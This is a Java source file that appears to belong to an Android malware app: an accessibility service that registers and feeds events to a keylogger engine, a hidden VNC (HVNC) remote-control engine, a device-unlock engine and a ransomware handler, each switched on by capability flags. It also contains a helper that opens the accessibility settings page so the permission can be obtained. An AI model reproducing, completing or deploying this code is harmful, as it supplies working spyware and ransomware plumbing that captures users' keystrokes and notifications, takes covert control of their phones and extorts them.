package com.fason.app.accessibility;

import android.accessibilityservice.AccessibilityService;
import android.content.Context;
import android.provider.Settings;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import com.fason.app.FasonApp;
import com.fason.app.core.config.Capabilities;
import com.fason.app.engine.Engines;
import com.fason.app.engine.hvnc.HvncEngine;
import com.fason.app.engine.keylogger.KeyloggerEngine;
import com.fason.app.engine.ransome.RansomeA11y;
import com.fason.app.engine.unlock.UnlockEngine;
import com.fason.app.permissions.PermissionManager;

public class FasonAccessibilityService extends AccessibilityService {
    private static final String TAG = "FasonA11y";
    private static volatile FasonAccessibilityService instance;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        Engines engines = Engines.get();
        if (engines != null) {
            if (Capabilities.enabled(Capabilities.KEYLOGGER)) {
                engines.registerKeylogger(new KeyloggerEngine(this));
            }
            if (Capabilities.enabled(Capabilities.HVNC)) {
                engines.registerHvnc(new HvncEngine(this));
            }
            if (Capabilities.enabled(Capabilities.UNLOCK)) {
                engines.registerUnlock(new UnlockEngine(this));
            }
        }
        Log.i(TAG, "Accessibility service connected");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        Engines engines = Engines.get();
        if (engines == null) return;
        try {
            int type = event.getEventType();
            if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
                type == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED ||
                type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ||
                type == AccessibilityEvent.TYPE_VIEW_FOCUSED ||
                type == AccessibilityEvent.TYPE_VIEW_CLICKED ||
                type == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
                KeyloggerEngine kl = engines.keylogger();
                if (kl != null) kl.onAccessibilityEvent(event);
            }
            if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
                type == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                HvncEngine hvnc = engines.hvnc();
                if (hvnc != null) hvnc.onAccessibilityEvent(event);
            }
            if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    && Capabilities.enabled(Capabilities.RANSOME)) {
                RansomeA11y.handleEvent(event, this);
            }
        } finally {
            try { event.recycle(); } catch (Exception ignored) {}
        }
    }

    @Override
    public void onInterrupt() {
        Log.w(TAG, "Service interrupted");
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        Engines engines = Engines.get();
        if (engines != null) {
            if (engines.keylogger() != null) engines.keylogger().shutdown();
            if (engines.unlock() != null) engines.unlock().shutdown();
            if (engines.hvnc() != null) engines.hvnc().stop();
            engines.unregisterKeylogger();
            engines.unregisterHvnc();
            engines.unregisterUnlock();
        }
        com.fason.app.engine.hvnc.HvncA11y.detach();
        instance = null;
        Log.i(TAG, "Service destroyed");
    }

    public static FasonAccessibilityService getInstance() {
        return instance;
    }

    public static boolean isEnabled() {
        try {
            return PermissionManager.hasAccessibilityAccess(FasonApp.getContext());
        } catch (Exception e) {
            return false;
        }
    }

    public static void openSettings() {
        try {
            Context ctx = FasonApp.getContext();
            android.content.Intent intent = new android.content.Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(intent);
        } catch (Exception ignored) {}
    }
}
